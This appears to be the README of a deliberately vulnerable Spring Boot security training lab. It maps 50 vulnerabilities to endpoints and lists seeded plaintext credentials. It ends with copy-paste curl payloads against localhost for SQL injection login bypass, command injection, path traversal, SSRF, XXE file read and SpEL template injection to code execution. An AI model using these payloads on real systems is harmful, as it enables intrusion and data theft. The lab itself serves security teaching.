# VulnLab - Deliberately Vulnerable User Management App

A **Spring Boot security training lab** built on top of the user-management project.
It contains **all 50 vulnerabilities** from the list below, implemented on purpose so
you can exploit and learn from each one.

> **WARNING: This application is intentionally vulnerable. Run it ONLY on localhost
> or inside an isolated VM. Never expose it to the internet.**

## Run it

```powershell
.\mvnw.cmd spring-boot:run
```

- App: http://localhost:8080
- H2 DB console (exposed, no auth): http://localhost:8080/h2-console (`jdbc:h2:file:./data/vulnlab`, user `sa`)
- Raw HTTP server for the CRLF lab: http://localhost:8081 (curl only)
- Database: H2 file at `./data/vulnlab` (self-contained, MySQL not needed)

Seeded users (plaintext passwords on purpose):
`admin/admin123`, `alice/password123`, `bob/summer2024`, `charlie/qwerty`, `mallory/hunter2`

## Vulnerability matrix

| # | Vulnerability | Where / how to exploit |
|---|---|---|
| 1 | SQL Injection | `POST /lab/sql/login`, `GET /lab/sql/search` (raw string-concat SQL). Page: `/injection.html` |
| 2 | Cross-Site Scripting (XSS) | `GET /lab/xss/reflected?name=`, stored comments, DOM XSS. Page: `/xss.html` |
| 3 | CSRF | `POST /lab/bank/transfer` (CSRF disabled in `SecurityConfig`). PoC: `/csrf-poc.html` |
| 4 | IDOR | `GET /api/v1/users/{id}` - any user's plaintext password. Page: `/idor.html` |
| 5 | Broken Access Control | `/lab/auth/panel?debug=true`, `/admin` without login. Page: `/auth.html` |
| 6 | Authentication Bypass | SQLi login bypass, trusted `X-Role` header. Page: `/auth.html` |
| 7 | Session Hijacking | Cookies without HttpOnly/Secure + XSS stealer `/lab/xss/steal`. Page: `/session.html` |
| 8 | Session Fixation | `/lab/session/init|login|whoami` - SID never rotated. Page: `/session.html` |
| 9 | Directory Traversal | `/lab/file/download?file=../../../../main/resources/application.properties`. Page: `/file.html` |
| 10 | Local File Inclusion (LFI) | `/lab/file/lfi?page=...`. Page: `/file.html` |
| 11 | Remote File Inclusion (RFI) | `/lab/file/rfi?url=...` - remote template + SpEL = RCE. Page: `/file.html` |
| 12 | SSRF | `/lab/ssrf/fetch?url=http://localhost:8080/internal/secret`. Page: `/ssrf.html` |
| 13 | XXE | `POST /lab/xxe/parse` (DTD + external entities enabled). Page: `/xxe.html` |
| 14 | SSTI | `/lab/ssti/eval?expr=...` (SpEL). Page: `/ssti.html` |
| 15 | Open Redirect | `/lab/redirect/go?url=https://evil.com`. Page: `/redirect.html` |
| 16 | Clickjacking | All security headers disabled. Pages: `/clickjacking.html`, `/clickjack-target.html` |
| 17 | HTTP Request Smuggling | Theory + PoC walkthrough: `/docs.html#smuggling` |
| 18 | Host Header Injection | `/lab/host/reset-link` (link built from Host header). Page: `/redirect.html` |
| 19 | CRLF Injection | Raw HTTP server on port 8081 + log poisoning `/lab/redirect/log`. Page: `/redirect.html` |
| 20 | Command Injection | `/lab/cmd/ping?host=127.0.0.1 & whoami`. Page: `/injection.html` |
| 21 | Prototype Pollution | JS lab with vulnerable merge(): `/proto.html?__proto__[isAdmin]=true` |
| 22 | CORS Misconfiguration | `/lab/cors/profile` reflects Origin + credentials; global `allowedOriginPatterns("*")`. Page: `/cors.html` |
| 23 | JWT Misconfiguration | `/lab/jwt/issue|verify` - alg=none, weak secret "secret", exp unchecked. Page: `/jwt.html` |
| 24 | Race Conditions | `/lab/logic/race/transfer` (3s check-then-act window, double spend). Page: `/race.html` |
| 25 | Business Logic Flaws | Coupon reuse, negative quantity, refund without purchase. Page: `/race.html` |
| 26 | Mass Assignment | `POST /api/v1/register` binds role/secretNote directly. Page: `/idor.html` |
| 27 | GraphQL Vulnerabilities | `POST /lab/graphql` - introspection, no authz, verbose errors. Page: `/graphql.html` |
| 28 | Web Cache Poisoning | `/lab/cache/poison` (naive cache, Host reflected). Page: `/cache.html` |
| 29 | Web Cache Deception | `/lab/cache/account/{suffix}` - sensitive data cached as `.css`. Page: `/cache.html` |
| 30 | Password Reset Vulnerabilities | `/lab/reset/request|confirm` - predictable token. Page: `/reset.html` |
| 31 | Information Disclosure | `/lab/debug/env`, `/actuator/*`, user enumeration. Page: `/info.html` |
| 32 | API Authorization Flaws | `DELETE /api/v1/admin/users/{id}` - zero checks. Page: `/idor.html` |
| 33 | Insecure Deserialization | `/lab/deser/process?data=<b64>` + `ExploitGadget`. Page: `/deser.html` |
| 34 | DNS Rebinding | Theory + PoC walkthrough: `/docs.html#dns-rebinding` |
| 35 | Subdomain Takeover | Theory + detection walkthrough: `/docs.html#subdomain-takeover` |
| 36 | Exposed Admin Panel | `/admin` - view all passwords, delete users. |
| 37 | Exposed .env File | `/lab/file/serverfiles?file=.env`. Page: `/server.html` |
| 38 | Exposed Git Directory | `/lab/file/serverfiles?file=.git/config`. Page: `/server.html` |
| 39 | Directory Listing | `/lab/file/browse?dir=C:/Users/Public`. Page: `/server.html` |
| 40 | Debug Mode Enabled | Stacktraces always, DEBUG logging, show-sql, devtools. Page: `/info.html` |
| 41 | Weak TLS Configuration | Theory + test commands: `/docs.html#weak-tls` |
| 42 | Missing Security Headers | `headers.defaultsDisabled()` in `SecurityConfig`. Checker: `/info.html` |
| 43 | Default Credentials | admin/admin123 seeded. Page: `/auth.html` |
| 44 | Outdated Software | `commons-collections 3.2.1` bundled (CVE-2015-7501). See `/docs.html#outdated-software` |
| 45 | Insecure File Permissions | Theory + find/icacls commands: `/docs.html#file-permissions` |
| 46 | Backup File Exposure | `/lab/file/serverfiles?file=users.sql.bak`. Page: `/server.html` |
| 47 | Verbose Error Messages | `/lab/debug/divide?a=1&b=0`, SQL errors leaked. Page: `/info.html` |
| 48 | Unrestricted HTTP Methods | TRACE enabled (Tomcat connector), all verbs on `/lab/debug/users/{id}`. Page: `/info.html` |
| 49 | Weak Password Policy | `/lab/auth/register` accepts any password. Page: `/auth.html` |
| 50 | Missing Rate Limiting | `/lab/auth/bruteforce-login` - unlimited attempts. Page: `/auth.html` |

## Structure

```
src/main/java/com/demo/demo
├── config/        SecurityConfig (CSRF off, all headers off), WeakSecurityBeans (CORS + TRACE)
├── vulnlab/
│   ├── controller/  one controller per vulnerability group (InjectionController, XssController, ...)
│   ├── entity/      VulnUser, Comment, Product, BankAccount (plaintext passwords)
│   ├── repository/  JPA repositories
│   ├── gadget/      ExploitGadget (deserialization payload)
│   └── service/     DataSeeder, NaiveCacheService, SessionStore, StolenCookies, RawHttpServer
src/main/resources/static/   all exercise pages (index.html + /css/style.css + per-vuln labs)
```

## Quick exploit list (copy-paste)

```bash
# SQLi auth bypass
curl -X POST "http://localhost:8080/lab/sql/login" -d "username=admin' --&password=x"

# Command injection
curl "http://localhost:8080/lab/cmd/ping?host=127.0.0.1%20%26%20whoami"

# Directory traversal
curl "http://localhost:8080/lab/file/download?file=../../../../main/resources/application.properties"

# SSRF to internal service
curl "http://localhost:8080/lab/ssrf/fetch?url=http://localhost:8080/internal/secret"

# XXE (Windows) - file read
curl -X POST http://localhost:8080/lab/xxe/parse -H "Content-Type: application/xml" \
  -d '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]><foo>&xxe;</foo>'

# SSTI -> RCE
curl "http://localhost:8080/lab/ssti/eval?expr=T(java.lang.Runtime).getRuntime().exec('calc')"

# Exposed .env
curl "http://localhost:8080/lab/file/serverfiles?file=.env"
```

## Notes on scope

- Vulnerabilities requiring external infrastructure (DNS rebinding, subdomain takeover, TLS, HTTP request smuggling) are provided as theory + PoC walkthroughs in `/docs.html`; everything else is a live, exploitable endpoint.
- This project is for **educational/authorized testing use only**.
